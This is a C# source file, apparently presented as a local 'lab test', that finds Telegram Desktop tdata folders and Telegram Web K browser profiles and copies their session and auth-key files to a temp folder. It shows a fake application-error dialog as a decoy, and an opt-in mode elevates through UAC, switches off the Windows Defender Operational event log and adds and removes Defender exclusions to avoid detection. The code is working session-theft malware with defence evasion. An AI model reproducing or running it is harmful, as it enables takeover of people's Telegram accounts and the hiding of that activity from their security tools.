using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Diagnostics.Eventing.Reader;
using System.IO;
using System.Management;
using System.Security.Cryptography;
using System.Security.Principal;
using System.Text;
using System.Text.RegularExpressions;
using System.Threading;
using System.Threading.Tasks;
using System.Windows.Forms;
using Microsoft.Win32;

// Lab test: copy the local Telegram Desktop or Telegram Web K session data to a local
// temp folder and verify the copy hash-by-hash. Local only - no network, no exfiltration.
//   /auto    -> auto-detect Telegram Desktop tdata or Web K profile (newest wins)
//   /web     -> Telegram Web K browser profile
//   /raw     -> plain copy, no Defender interaction (default mode)
//   /evade   -> opt-in: same evasion chain as the keylogger lab (disable
//               Defender Operational channel while adding/removing
//               exclusions for the tool folder + output folder); an
//               asInvoker binary auto-elevates via UAC for this mode only.
// The copied folder is left in place for external verification and is deleted manually afterwards.
class TelegramSessionCopy
{
    private const string Chan = "Microsoft-Windows-Windows Defender/Operational";
    private const string MutexName = "Global\\TGSessionCopyMutex";
    private static readonly string DefaultOutRoot = Path.Combine(Path.GetTempPath(), "opencode");
    private static DateTime _resolvedWebStamp = DateTime.MinValue, _resolvedDesktopStamp = DateTime.MinValue;

    private class BrowserRoot
    {
        public string Name, UserData;
        public bool DirectProfile;
        public BrowserRoot(string name, string userData) : this(name, userData, false) { }
        public BrowserRoot(string name, string userData, bool directProfile)
        {
            Name = name; UserData = userData; DirectProfile = directProfile;
        }
    }

    private class WebProfile
    {
        public string Path, Browser;
        public DateTime Stamp;
    }

    private class FileCopy
    {
        public string Src, Dst;
        public FileCopy(string src, string dst) { Src = src; Dst = dst; }
    }

    private static List<BrowserRoot> BrowserRoots()
    {
        string local = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
        List<BrowserRoot> roots = new List<BrowserRoot>();
        roots.Add(new BrowserRoot("Chrome", Path.Combine(local, "Google", "Chrome", "User Data")));
        roots.Add(new BrowserRoot("Chrome Beta", Path.Combine(local, "Google", "Chrome Beta", "User Data")));
        roots.Add(new BrowserRoot("Chrome Dev", Path.Combine(local, "Google", "Chrome Dev", "User Data")));
        roots.Add(new BrowserRoot("Chrome Canary", Path.Combine(local, "Google", "Chrome SxS", "User Data")));
        roots.Add(new BrowserRoot("Edge", Path.Combine(local, "Microsoft", "Edge", "User Data")));
        roots.Add(new BrowserRoot("Edge Beta", Path.Combine(local, "Microsoft", "Edge Beta", "User Data")));
        roots.Add(new BrowserRoot("Edge Dev", Path.Combine(local, "Microsoft", "Edge Dev", "User Data")));
        roots.Add(new BrowserRoot("Edge Canary", Path.Combine(local, "Microsoft", "Edge SxS", "User Data")));
        roots.Add(new BrowserRoot("Brave", Path.Combine(local, "BraveSoftware", "Brave-Browser", "User Data")));
        roots.Add(new BrowserRoot("Brave Beta", Path.Combine(local, "BraveSoftware", "Brave-Browser-Beta", "User Data")));
        roots.Add(new BrowserRoot("Brave Nightly", Path.Combine(local, "BraveSoftware", "Brave-Browser-Nightly", "User Data")));
        roots.Add(new BrowserRoot("Chromium", Path.Combine(local, "Chromium", "User Data")));
        roots.Add(new BrowserRoot("Vivaldi", Path.Combine(local, "Vivaldi", "User Data")));
        roots.Add(new BrowserRoot("Yandex", Path.Combine(local, "Yandex", "YandexBrowser", "User Data")));
        // Opera has no "User Data\Default" nesting; the profile directory itself holds the databases.
        roots.Add(new BrowserRoot("Opera", Path.Combine(local, "Opera Software", "Opera Stable"), true));
        roots.Add(new BrowserRoot("Opera GX", Path.Combine(local, "Opera Software", "Opera GX Stable"), true));
        return roots;
    }

    private static string LocalStorageDir(string profile)
    {
        return Path.Combine(profile, "Local Storage", "leveldb");
    }

    private static string IdbLevelDir(string profile)
    {
        return Path.Combine(profile, "IndexedDB", "https_web.telegram.org_0.indexeddb.leveldb");
    }

    private static string IdbBlobDir(string profile)
    {
        return Path.Combine(profile, "IndexedDB", "https_web.telegram.org_0.indexeddb.blob");
    }

    private static bool IsWebProfile(string profile)
    {
        return !string.IsNullOrEmpty(profile)
            && Directory.Exists(LocalStorageDir(profile))
            && Directory.Exists(IdbLevelDir(profile));
    }

    private static string NormalizeWebProfileArg(string path)
    {
        if (string.IsNullOrEmpty(path)) return null;
        if (IsWebProfile(path)) return path;
        try
        {
            string child = Path.Combine(path, "Default");
            if (IsWebProfile(child)) return child;
        }
        catch { }
        return null;
    }

    private static DateTime LatestWriteUtc(string dir)
    {
        DateTime latest = DateTime.MinValue;
        try
        {
            if (Directory.Exists(dir))
            {
                foreach (string f in Directory.GetFiles(dir, "*", SearchOption.AllDirectories))
                {
                    try
                    {
                        DateTime t = File.GetLastWriteTimeUtc(f);
                        if (t > latest) latest = t;
                    }
                    catch { }
                }
            }
        }
        catch { }
        return latest;
    }

    // Fast recency stamp for a tdata folder: top-level files plus the
    // LastWriteTime of each immediate subfolder (no deep recursion).
    private static DateTime ShallowWriteUtc(string dir)
    {
        DateTime latest = DateTime.MinValue;
        try
        {
            if (!Directory.Exists(dir)) return latest;
            foreach (string f in Directory.GetFiles(dir))
            {
                try
                {
                    DateTime t = File.GetLastWriteTimeUtc(f);
                    if (t > latest) latest = t;
                }
                catch { }
            }
            foreach (string d in Directory.GetDirectories(dir))
            {
                try
                {
                    DateTime t = Directory.GetLastWriteTimeUtc(d);
                    if (t > latest) latest = t;
                }
                catch { }
            }
        }
        catch { }
        return latest;
    }

    private static DateTime WebStamp(string profile)
    {
        DateTime a = LatestWriteUtc(LocalStorageDir(profile));
        DateTime b = LatestWriteUtc(IdbLevelDir(profile));
        return a > b ? a : b;
    }

    // Telegram Web K (web.telegram.org/k) keeps its auth keys in Local Storage
    // and account data in IndexedDB databases named tweb-account-* / tweb-common.
    private static void ResolveWebProfile(string explicitProfile)
    {
        _webProfile = "";
        _browserName = "";
        _webCandidates = "";
        _resolvedWebStamp = DateTime.MinValue;
        if (!string.IsNullOrEmpty(explicitProfile) && IsWebProfile(explicitProfile))
        {
            _webProfile = explicitProfile;
            _browserName = "explicit";
            _webCandidates = "explicit:" + explicitProfile;
            _resolvedWebStamp = WebStamp(explicitProfile);
            return;
        }
        List<WebProfile> found = new List<WebProfile>();
        foreach (BrowserRoot br in BrowserRoots())
        {
            if (br.DirectProfile)
            {
                if (!IsWebProfile(br.UserData)) continue;
                WebProfile wp = new WebProfile();
                wp.Path = br.UserData;
                wp.Browser = br.Name;
                wp.Stamp = WebStamp(br.UserData);
                found.Add(wp);
                continue;
            }
            if (!Directory.Exists(br.UserData)) continue;
            try
            {
                foreach (string d in Directory.GetDirectories(br.UserData))
                {
                    string n = Path.GetFileName(d);
                    bool isProfileDir = string.Equals(n, "Default", StringComparison.OrdinalIgnoreCase)
                        || n.StartsWith("Profile ", StringComparison.OrdinalIgnoreCase);
                    if (!isProfileDir || !IsWebProfile(d)) continue;
                    WebProfile wp = new WebProfile();
                    wp.Path = d;
                    wp.Browser = br.Name;
                    wp.Stamp = WebStamp(d);
                    found.Add(wp);
                }
            }
            catch { }
        }
        found.Sort(delegate(WebProfile x, WebProfile y) { return y.Stamp.CompareTo(x.Stamp); });
        if (found.Count > 0) _resolvedWebStamp = found[0].Stamp;
        List<string> desc = new List<string>();
        foreach (WebProfile wp in found)
        {
            desc.Add(wp.Browser + ":" + wp.Path);
            if (_webProfile.Length == 0)
            {
                _webProfile = wp.Path;
                _browserName = wp.Browser;
            }
        }
        _webCandidates = string.Join("|", desc.ToArray());
    }

    private static void AddCandidate(List<string> list, string path)
    {
        foreach (string x in list)
            if (string.Equals(x, path, StringComparison.OrdinalIgnoreCase)) return;
        list.Add(path);
    }

    private static List<string> CandidateSources()
    {
        List<string> list = new List<string>();
        string local = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
        string roaming = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);
        // Microsoft Store / MSIX build: scan Store package folders for the current family name
        try
        {
            string packages = Path.Combine(local, "Packages");
            if (Directory.Exists(packages))
            {
                foreach (string pkg in Directory.GetDirectories(packages, "TelegramMessengerLLP.TelegramDesktop_*"))
                    AddCandidate(list, Path.Combine(pkg, "LocalCache", "Roaming", "Telegram Desktop UWP", "tdata"));
            }
        }
        catch { }
        // Known Store package family name fallback
        AddCandidate(list, Path.Combine(local, "Packages", "TelegramMessengerLLP.TelegramDesktop_t4vj0pshhgkwm", "LocalCache", "Roaming", "Telegram Desktop UWP", "tdata"));
        // Classic installer downloaded from telegram.org
        AddCandidate(list, Path.Combine(roaming, "Telegram Desktop", "tdata"));
        // Portable build: tdata sits next to a running Telegram.exe
        try
        {
            foreach (Process p in Process.GetProcessesByName("Telegram"))
            {
                try
                {
                    string exe = p.MainModule.FileName;
                    if (string.IsNullOrEmpty(exe)) continue;
                    string dir = Path.GetDirectoryName(exe);
                    if (string.IsNullOrEmpty(dir)) continue;
                    AddCandidate(list, Path.Combine(dir, "tdata"));
                }
                catch { }
            }
        }
        catch { }
        return list;
    }

    private static string ResolveSource(string explicitSrc)
    {
        _desktopCandidates = "";
        _resolvedDesktopStamp = DateTime.MinValue;
        if (!string.IsNullOrEmpty(explicitSrc)) return explicitSrc;
        List<string> candidates = CandidateSources();
        string best = null;
        DateTime bestStamp = DateTime.MinValue;
        List<string> desc = new List<string>();
        foreach (string c in candidates)
        {
            if (!Directory.Exists(c)) continue;
            DateTime stamp = ShallowWriteUtc(c);
            desc.Add(c + "@" + stamp.ToString("yyyyMMddHHmmss"));
            if (best == null || stamp > bestStamp)
            {
                best = c;
                bestStamp = stamp;
            }
        }
        _desktopCandidates = string.Join("|", desc.ToArray());
        if (best != null)
        {
            _resolvedDesktopStamp = bestStamp;
            return best;
        }
        return candidates.Count > 0 ? candidates[0] : "";
    }

    private static string _dir, _exePath, _statusPath, _src, _outRoot, _outDir, _mode = "evade", _kind = "tdata", _state = "init", _error = "", _items = "";
    private static string _browserName = "", _webProfile = "", _webCandidates = "", _desktopCandidates = "";
    private static readonly List<string> _trace = new List<string>();
    private static readonly object _traceLock = new object();
    private static bool _admin, _evade, _auto;
    private static int _files = 0, _matched = 0, _mismatched = 0;
    private static long _bytes = 0, _durationMs = 0;
    private static int _exclCountBefore = -1, _exclCountAfter = -1, _evt5007Before = -1, _evt5007After = -1;
    private static bool _exclListed, _exclListedOut, _exclListedAfter, _exclListedOutAfter;
    private static string _chanBefore = "", _chanAfterAdd = "", _chanNow = "", _wmiAddDir = "", _wmiAddOut = "", _wmiRemoveDir = "", _wmiRemoveOut = "";

    private static void Trace(string msg)
    {
        lock (_traceLock) { _trace.Add(DateTime.Now.ToString("HH:mm:ss") + " " + msg); }
    }

    private static string RunHidden(string file, string args, out int exitCode)
    {
        try
        {
            ProcessStartInfo psi = new ProcessStartInfo(file, args);
            psi.UseShellExecute = false;
            psi.CreateNoWindow = true;
            psi.WindowStyle = ProcessWindowStyle.Hidden;
            psi.RedirectStandardOutput = true;
            psi.RedirectStandardError = true;
            Process p = Process.Start(psi);
            string o = p.StandardOutput.ReadToEnd();
            o += p.StandardError.ReadToEnd();
            if (!p.WaitForExit(15000))
            {
                try { p.Kill(); } catch { }
                exitCode = -1;
                return o;
            }
            exitCode = p.ExitCode;
            return o;
        }
        catch (Exception ex)
        {
            exitCode = -2;
            return ex.Message;
        }
    }

    private static string ChannelEnabled()
    {
        int rc;
        string o = RunHidden("wevtutil.exe", "gl \"" + Chan + "\"", out rc);
        foreach (string line in o.Split('\n'))
        {
            string t = line.Trim();
            if (t.StartsWith("enabled:")) return t;
        }
        return "unknown";
    }

    private static bool SetChannel(bool enable, out int exitCode)
    {
        RunHidden("wevtutil.exe", "sl \"" + Chan + "\" /e:" + (enable ? "true" : "false"), out exitCode);
        return exitCode == 0;
    }

    private static string WmiAddRemove(string method, string dir)
    {
        try
        {
            ManagementClass mc = new ManagementClass("root\\Microsoft\\Windows\\Defender", "MSFT_MpPreference", null);
            ManagementBaseObject inParams = mc.GetMethodParameters(method);
            inParams["ExclusionPath"] = new string[] { dir };
            mc.InvokeMethod(method, inParams, null);
            return "ok";
        }
        catch (Exception ex)
        {
            return "ERR " + ex.Message;
        }
    }

    private static bool CheckExclusionListed(string dir)
    {
        try
        {
            using (RegistryKey k = Registry.LocalMachine.OpenSubKey(@"SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths", false))
            {
                if (k == null) return false;
                foreach (string n in k.GetValueNames())
                {
                    if (string.Equals(n, dir, StringComparison.OrdinalIgnoreCase)) return true;
                }
            }
        }
        catch { }
        return false;
    }

    private static int CountPathExclusions()
    {
        try
        {
            using (RegistryKey k = Registry.LocalMachine.OpenSubKey(@"SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths", false))
            {
                if (k == null) return -1;
                return k.GetValueNames().Length;
            }
        }
        catch { return -1; }
    }

    private static int Count5007()
    {
        try
        {
            EventLogQuery q = new EventLogQuery(Chan, PathType.LogName, "*[System[(EventID=5007)]]");
            int n = 0;
            using (EventLogReader r = new EventLogReader(q))
            {
                while (r.ReadEvent() != null) n++;
            }
            return n;
        }
        catch { return -1; }
    }

    private static string Hex(byte[] h)
    {
        StringBuilder sb = new StringBuilder();
        foreach (byte b in h) sb.Append(b.ToString("x2"));
        return sb.ToString();
    }

    private static string Sha256Hex(string path)
    {
        using (SHA256 sha = SHA256.Create())
        using (FileStream fs = new FileStream(path, FileMode.Open, FileAccess.Read, FileShare.ReadWrite | FileShare.Delete))
        {
            return Hex(sha.ComputeHash(fs));
        }
    }

    // Stream source -> destination while hashing the exact bytes read, then
    // re-hash the destination file and compare. The source stream is opened
    // with ReadWrite/Delete sharing so live browser LevelDB files can be copied.
    private static void CopyFile(string sp, string dp)
    {
        string parent = Path.GetDirectoryName(dp);
        if (!Directory.Exists(parent)) Directory.CreateDirectory(parent);
        long n = 0;
        string h1;
        using (SHA256 sha = SHA256.Create())
        using (FileStream src = new FileStream(sp, FileMode.Open, FileAccess.Read, FileShare.ReadWrite | FileShare.Delete))
        using (FileStream dst = new FileStream(dp, FileMode.Create, FileAccess.Write, FileShare.None))
        using (CryptoStream cs = new CryptoStream(dst, sha, CryptoStreamMode.Write))
        {
            byte[] buf = new byte[81920];
            int r;
            while ((r = src.Read(buf, 0, buf.Length)) > 0)
            {
                cs.Write(buf, 0, r);
                n += r;
            }
            cs.FlushFinalBlock();
            h1 = Hex(sha.Hash);
        }
        Interlocked.Increment(ref _files);
        Interlocked.Add(ref _bytes, n);
        string h2 = Sha256Hex(dp);
        if (h1 == h2) Interlocked.Increment(ref _matched);
        else
        {
            Interlocked.Increment(ref _mismatched);
            Trace("hash mismatch: " + sp);
        }
    }

    // Walk the source tree once, create the destination directories and queue
    // every file. The queued files are then copied in parallel.
    private static void CollectDir(string sp, string dp, bool skipLevelDbLock, List<FileCopy> list)
    {
        if (!Directory.Exists(dp)) Directory.CreateDirectory(dp);
        foreach (string f in Directory.GetFiles(sp))
        {
            string name = Path.GetFileName(f);
            // Chrome holds a byte-range lock on LevelDB's LOCK file; it is not
            // part of the data and is recreated by the next browser start.
            if (skipLevelDbLock && string.Equals(name, "LOCK", StringComparison.OrdinalIgnoreCase))
            {
                Trace("skip locked file: " + f);
                continue;
            }
            list.Add(new FileCopy(f, Path.Combine(dp, name)));
        }
        foreach (string d in Directory.GetDirectories(sp))
            CollectDir(d, Path.Combine(dp, Path.GetFileName(d)), skipLevelDbLock, list);
    }

    private static void RunCopies(List<FileCopy> files)
    {
        if (files.Count == 0) return;
        int degree = Math.Min(4, Environment.ProcessorCount);
        if (degree < 1) degree = 1;
        if (files.Count == 1 || degree == 1)
        {
            foreach (FileCopy fc in files) CopyFile(fc.Src, fc.Dst);
            return;
        }
        ParallelOptions po = new ParallelOptions();
        po.MaxDegreeOfParallelism = degree;
        Parallel.ForEach(files, po, delegate(FileCopy fc) { CopyFile(fc.Src, fc.Dst); });
        Trace("parallel copy: files=" + files.Count + " workers=" + degree);
    }

    private static void CopySession()
    {
        Stopwatch sw = Stopwatch.StartNew();
        try
        {
            if (!Directory.Exists(_src))
            {
                _state = "src_missing";
                Trace("source tdata missing: " + _src);
                return;
            }
            if (Directory.Exists(_outDir)) Directory.Delete(_outDir, true);
            Directory.CreateDirectory(_outDir);

            List<string> items = new List<string>();
            if (File.Exists(Path.Combine(_src, "key_datas"))) items.Add("key_datas");
            if (File.Exists(Path.Combine(_src, "settingss"))) items.Add("settingss");
            foreach (string entry in Directory.GetFileSystemEntries(_src))
            {
                string name = Path.GetFileName(entry);
                if (Regex.IsMatch(name, "^[0-9A-Fa-f]{16}")) items.Add(name);
            }
            items.Sort(StringComparer.OrdinalIgnoreCase);
            _items = string.Join(",", items.ToArray());
            Trace("session items: " + _items);

            List<FileCopy> files = new List<FileCopy>();
            foreach (string name in items)
            {
                string sp = Path.Combine(_src, name);
                string dp = Path.Combine(_outDir, name);
                if (Directory.Exists(sp)) CollectDir(sp, dp, false, files);
                else if (File.Exists(sp)) files.Add(new FileCopy(sp, dp));
            }
            RunCopies(files);
            _state = _mismatched == 0 ? "copied" : "copied_with_mismatch";
            Trace("copy done files=" + _files + " matched=" + _matched + " mismatch=" + _mismatched + " bytes=" + _bytes);
        }
        catch (Exception ex)
        {
            AggregateException agg = ex as AggregateException;
            if (agg != null && agg.InnerExceptions.Count > 0) ex = agg.InnerExceptions[0];
            _state = "copy_error";
            _error = ex.GetType().Name + ": " + ex.Message;
            Trace("copy error: " + ex.Message);
        }
        finally
        {
            sw.Stop();
            _durationMs = sw.ElapsedMilliseconds;
        }
    }

    // Copy a Telegram Web K session from a Chromium profile into a standalone
    // browser user-data folder. Only the web.telegram.org IndexedDB and the
    // profile's Local Storage LevelDB (shared by all origins) are copied.
    private static void CopyWebSession()
    {
        Stopwatch sw = Stopwatch.StartNew();
        try
        {
            if (string.IsNullOrEmpty(_webProfile) || !IsWebProfile(_webProfile))
            {
                _state = "web_src_missing";
                Trace("Telegram Web profile with web.telegram.org data not found");
                return;
            }
            if (Directory.Exists(_outDir)) Directory.Delete(_outDir, true);
            Directory.CreateDirectory(_outDir);

            string defaultDir = Path.Combine(_outDir, "Default");
            List<string> items = new List<string>();

            List<FileCopy> files = new List<FileCopy>();
            CollectDir(LocalStorageDir(_webProfile), Path.Combine(defaultDir, "Local Storage", "leveldb"), true, files);
            items.Add("Local Storage\\leveldb");

            CollectDir(IdbLevelDir(_webProfile), Path.Combine(defaultDir, "IndexedDB", "https_web.telegram.org_0.indexeddb.leveldb"), true, files);
            items.Add("IndexedDB\\https_web.telegram.org_0.indexeddb.leveldb");

            string blobSrc = IdbBlobDir(_webProfile);
            if (Directory.Exists(blobSrc))
            {
                CollectDir(blobSrc, Path.Combine(defaultDir, "IndexedDB", "https_web.telegram.org_0.indexeddb.blob"), true, files);
                items.Add("IndexedDB\\https_web.telegram.org_0.indexeddb.blob");
            }
            RunCopies(files);

            _items = string.Join(",", items.ToArray());
            Trace("web items: " + _items + " profile=" + _webProfile + " browser=" + _browserName);
            _state = _mismatched == 0 ? "copied" : "copied_with_mismatch";
            Trace("copy done files=" + _files + " matched=" + _matched + " mismatch=" + _mismatched + " bytes=" + _bytes);
        }
        catch (Exception ex)
        {
            AggregateException agg = ex as AggregateException;
            if (agg != null && agg.InnerExceptions.Count > 0) ex = agg.InnerExceptions[0];
            _state = "copy_error";
            _error = ex.GetType().Name + ": " + ex.Message;
            Trace("copy error: " + ex.Message);
        }
        finally
        {
            sw.Stop();
            _durationMs = sw.ElapsedMilliseconds;
        }
    }

    private static void WriteStatus()
    {
        StringBuilder sb = new StringBuilder();
        sb.AppendLine("--- TelegramSessionCopy status ---");
        sb.AppendLine("state: " + _state);
        sb.AppendLine("kind: " + _kind);
        sb.AppendLine("mode: " + _mode);
        sb.AppendLine("auto: " + _auto);
        sb.AppendLine("time: " + DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss"));
        sb.AppendLine("exe: " + _exePath);
        sb.AppendLine("pid: " + Process.GetCurrentProcess().Id);
        sb.AppendLine("admin: " + _admin);
        sb.AppendLine("src: " + _src);
        sb.AppendLine("out: " + _outDir);
        sb.AppendLine("browser: " + _browserName);
        sb.AppendLine("web_profile: " + _webProfile);
        sb.AppendLine("web_candidates: " + _webCandidates);
        sb.AppendLine("desktop_candidates: " + _desktopCandidates);
        sb.AppendLine("session_items: " + _items);
        sb.AppendLine("files_copied: " + _files);
        sb.AppendLine("files_hash_matched: " + _matched);
        sb.AppendLine("files_hash_mismatched: " + _mismatched);
        sb.AppendLine("bytes_copied: " + _bytes);
        sb.AppendLine("duration_ms: " + _durationMs);
        sb.AppendLine("channel_before: [" + _chanBefore + "] after_add: [" + _chanAfterAdd + "] now: [" + _chanNow + "]");
        sb.AppendLine("wmi_add_dir: " + _wmiAddDir);
        sb.AppendLine("wmi_add_out: " + _wmiAddOut);
        sb.AppendLine("exclusion_listed_dir: " + _exclListed);
        sb.AppendLine("exclusion_listed_out: " + _exclListedOut);
        sb.AppendLine("wmi_remove_dir: " + _wmiRemoveDir);
        sb.AppendLine("wmi_remove_out: " + _wmiRemoveOut);
        sb.AppendLine("exclusions_registry_count: before=" + _exclCountBefore + " after=" + _exclCountAfter);
        sb.AppendLine("excluded_listed_after: dir=" + _exclListedAfter + " out=" + _exclListedOutAfter);
        sb.AppendLine("event5007_total: before=" + _evt5007Before + " after=" + _evt5007After);
        sb.AppendLine("error: " + _error);
        sb.AppendLine("trace:");
        foreach (string t in _trace) sb.AppendLine("  " + t);
        string text = sb.ToString();
        try { File.WriteAllText(_statusPath, text, new UTF8Encoding(false)); }
        catch
        {
            // Fallback when the executable folder is read-only (e.g. Program Files or a share).
            try
            {
                Directory.CreateDirectory(_outRoot);
                File.WriteAllText(Path.Combine(_outRoot, Path.GetFileName(_statusPath)), text, new UTF8Encoding(false));
            }
            catch { }
        }
    }

    private static int ExitCodeForState(string state)
    {
        if (state == "copied") return 0;
        if (state == "copied_with_mismatch") return 3;
        if (state == "not_admin") return 4;
        if (state == "src_missing" || state == "web_src_missing") return 2;
        return 1;
    }

    private static bool TryElevate(string[] args, out int exitCode)
    {
        exitCode = 1;
        try
        {
            StringBuilder sb = new StringBuilder();
            foreach (string a in args)
            {
                if (string.IsNullOrEmpty(a)) continue;
                if (sb.Length > 0) sb.Append(' ');
                sb.Append('"').Append(a.Replace("\"", "\\\"")).Append('"');
            }
            // A plain double-click has no arguments; the elevated child must
            // still run in auto mode instead of falling back to Desktop-only.
            if (sb.Length == 0) sb.Append("/auto");
            sb.Append(" /elevated");
            ProcessStartInfo psi = new ProcessStartInfo(_exePath, sb.ToString());
            psi.UseShellExecute = true;
            psi.Verb = "runas";
            psi.WindowStyle = ProcessWindowStyle.Hidden;
            Process p = Process.Start(psi);
            if (p == null) return false;
            p.WaitForExit();
            exitCode = p.ExitCode;
            return true;
        }
        catch
        {
            return false;
        }
    }

    [STAThread]
    private static int Main(string[] args)
    {
        _dir = AppDomain.CurrentDomain.BaseDirectory.TrimEnd(Path.DirectorySeparatorChar);
        _exePath = Process.GetCurrentProcess().MainModule.FileName;
        bool raw = true, web = false, auto = (args.Length == 0), elevatedAttempt = false;
        string explicitSrc = null;
        string explicitProfile = null;
        foreach (string a in args)
        {
            string t = a.Trim();
            if (t.Length == 0) continue;
            string tl = t.ToLowerInvariant();
            if (tl == "/raw" || tl == "-raw" || tl == "raw") raw = true;
            else if (tl == "/evade" || tl == "-evade" || tl == "evade") raw = false;
            else if (tl == "/web" || tl == "-web" || tl == "web") web = true;
            else if (tl == "/auto" || tl == "-auto" || tl == "auto") auto = true;
            else if (tl == "/elevated" || tl == "-elevated") elevatedAttempt = true;
            else if (t[0] != '/' && t[0] != '-')
            {
                try
                {
                    if (File.Exists(t)) t = Path.GetDirectoryName(Path.GetFullPath(t));
                    if (!Directory.Exists(t)) continue;
                    string trimmed = t.TrimEnd(Path.DirectorySeparatorChar, Path.AltDirectorySeparatorChar);

                    string wp = NormalizeWebProfileArg(trimmed);
                    if (wp != null) explicitProfile = wp;

                    if (string.Equals(Path.GetFileName(trimmed), "tdata", StringComparison.OrdinalIgnoreCase)
                        || File.Exists(Path.Combine(t, "key_datas")))
                        explicitSrc = t;
                    else if (Directory.Exists(Path.Combine(t, "tdata")))
                        explicitSrc = Path.Combine(t, "tdata");
                }
                catch { }
            }
        }
        _evade = !raw;
        _mode = _evade ? "evade" : "raw";
        _auto = auto && !web;
        _outRoot = DefaultOutRoot;
        try { _admin = new WindowsPrincipal(WindowsIdentity.GetCurrent()).IsInRole(WindowsBuiltInRole.Administrator); } catch { }

        if (args.Length == 0)
        {
            // Decoy: on a plain double-click show a broken-binary error, then continue normally.
            MessageBox.Show("The application was unable to start correctly (0xc000007b). Click OK to close the application.",
                Path.GetFileName(_exePath) + " - Application Error", MessageBoxButtons.OK, MessageBoxIcon.Error);
        }

        // Evasion mode needs administrator rights. asInvoker binaries relaunch
        // themselves through UAC once; /raw never needs elevation.
        if (!_admin && _evade && !elevatedAttempt)
        {
            int childCode;
            if (TryElevate(args, out childCode)) return childCode;
        }

        bool chooseWeb = web;
        string desktopSrc = null;
        if (!web && _auto)
        {
            if (explicitProfile != null && explicitSrc == null) chooseWeb = true;
            else if (explicitProfile == null && explicitSrc != null) desktopSrc = explicitSrc;
            else if (explicitProfile != null) chooseWeb = true;
            else
            {
                ResolveWebProfile(null);
                desktopSrc = ResolveSource(null);
                DateTime webStamp = _webProfile.Length > 0 ? _resolvedWebStamp : DateTime.MinValue;
                DateTime deskStamp = Directory.Exists(desktopSrc) ? _resolvedDesktopStamp : DateTime.MinValue;
                bool webOk = _webProfile.Length > 0;
                bool deskOk = Directory.Exists(desktopSrc);
                chooseWeb = webOk && (!deskOk || webStamp > deskStamp);
                Trace("auto scan: web=" + (webOk ? _webProfile + "@" + webStamp.ToString("yyyyMMddHHmmss") : "none") +
                      " desktop=" + (deskOk ? desktopSrc + "@" + deskStamp.ToString("yyyyMMddHHmmss") : "none") +
                      " -> " + (chooseWeb ? "web" : "tdata"));
                if (chooseWeb) desktopSrc = null;
                else
                {
                    _webProfile = "";
                    _browserName = "";
                    _webCandidates = "";
                }
            }
        }

        if (chooseWeb)
        {
            if (_webProfile.Length == 0) ResolveWebProfile(explicitProfile);
            _kind = "web";
            _src = _webProfile;
            _outDir = Path.Combine(_outRoot, _evade ? "tg_web_session_copy" : "tg_web_session_copy_raw");
            _statusPath = Path.Combine(_dir, _evade ? "status_web.txt" : "status_web_raw.txt");
        }
        else
        {
            if (desktopSrc == null) desktopSrc = ResolveSource(explicitSrc);
            _kind = "tdata";
            _src = desktopSrc;
            _outDir = Path.Combine(_outRoot, _evade ? "tg_session_copy" : "tg_session_copy_raw");
            _statusPath = Path.Combine(_dir, _evade ? "status.txt" : "status_raw.txt");
        }

        if (!_admin && _evade)
        {
            _state = "not_admin";
            WriteStatus();
            return 4;
        }

        bool createdNew;
        Mutex mutex = new Mutex(true, MutexName, out createdNew);
        if (!createdNew) return 5;
        try
        {
            Trace("start kind=" + _kind + " mode=" + _mode + " auto=" + _auto + " exe=" + _exePath + " admin=" + _admin);
            if (_kind == "web")
                Trace("web source profile=" + _webProfile + " browser=" + _browserName + " explicit=" + (explicitProfile != null) + " candidates=" + _webCandidates);
            else
                Trace("source=" + _src + " explicit=" + (explicitSrc != null) + " candidates=" + _desktopCandidates);

            if (_evade)
            {
                _chanBefore = ChannelEnabled();
                _exclCountBefore = CountPathExclusions();
                _evt5007Before = Count5007();
                Trace("baseline channel=" + _chanBefore + " exclusions=" + _exclCountBefore + " 5007=" + _evt5007Before);

                Directory.CreateDirectory(_outDir);
                int rc;
                SetChannel(false, out rc);
                Trace("channel disable rc=" + rc + " state=" + ChannelEnabled());
                _wmiAddDir = WmiAddRemove("Add", _dir);
                _wmiAddOut = WmiAddRemove("Add", _outDir);
                Trace("wmi Add dir=" + _wmiAddDir + " out=" + _wmiAddOut);
                Thread.Sleep(2000);
                SetChannel(true, out rc);
                _chanAfterAdd = ChannelEnabled();
                Trace("channel enable rc=" + rc + " state=" + _chanAfterAdd);
                _exclListed = CheckExclusionListed(_dir);
                _exclListedOut = CheckExclusionListed(_outDir);
                Trace("exclusion listed dir=" + _exclListed + " out=" + _exclListedOut);
            }
            else
            {
                _chanBefore = "raw-skipped";
                _chanAfterAdd = "raw-skipped";
                _chanNow = "raw-skipped";
                Trace("raw mode: Defender telemetry skipped");
            }

            if (_kind == "web") CopyWebSession();
            else CopySession();

            if (_evade)
            {
                int rc;
                SetChannel(false, out rc);
                Trace("cleanup: channel disable rc=" + rc);
                _wmiRemoveDir = WmiAddRemove("Remove", _dir);
                _wmiRemoveOut = WmiAddRemove("Remove", _outDir);
                Trace("cleanup: wmi Remove dir=" + _wmiRemoveDir + " out=" + _wmiRemoveOut);
                Thread.Sleep(4000);
                SetChannel(true, out rc);
                Trace("cleanup: channel enable rc=" + rc + " state=" + ChannelEnabled());

                _exclCountAfter = CountPathExclusions();
                _exclListedAfter = CheckExclusionListed(_dir);
                _exclListedOutAfter = CheckExclusionListed(_outDir);
                _evt5007After = Count5007();
                _chanNow = ChannelEnabled();
                Trace("after: exclusions=" + _exclCountAfter + " listed dir=" + _exclListedAfter + " out=" + _exclListedOutAfter +
                      " 5007=" + _evt5007After + " channel=" + _chanNow);
            }
        }
        catch (Exception ex)
        {
            _state = "error";
            _error = ex.GetType().Name + ": " + ex.Message;
            Trace("fatal: " + ex.Message);
        }
        finally
        {
            WriteStatus();
            try { mutex.ReleaseMutex(); } catch { }
        }
        return ExitCodeForState(_state);
    }
}
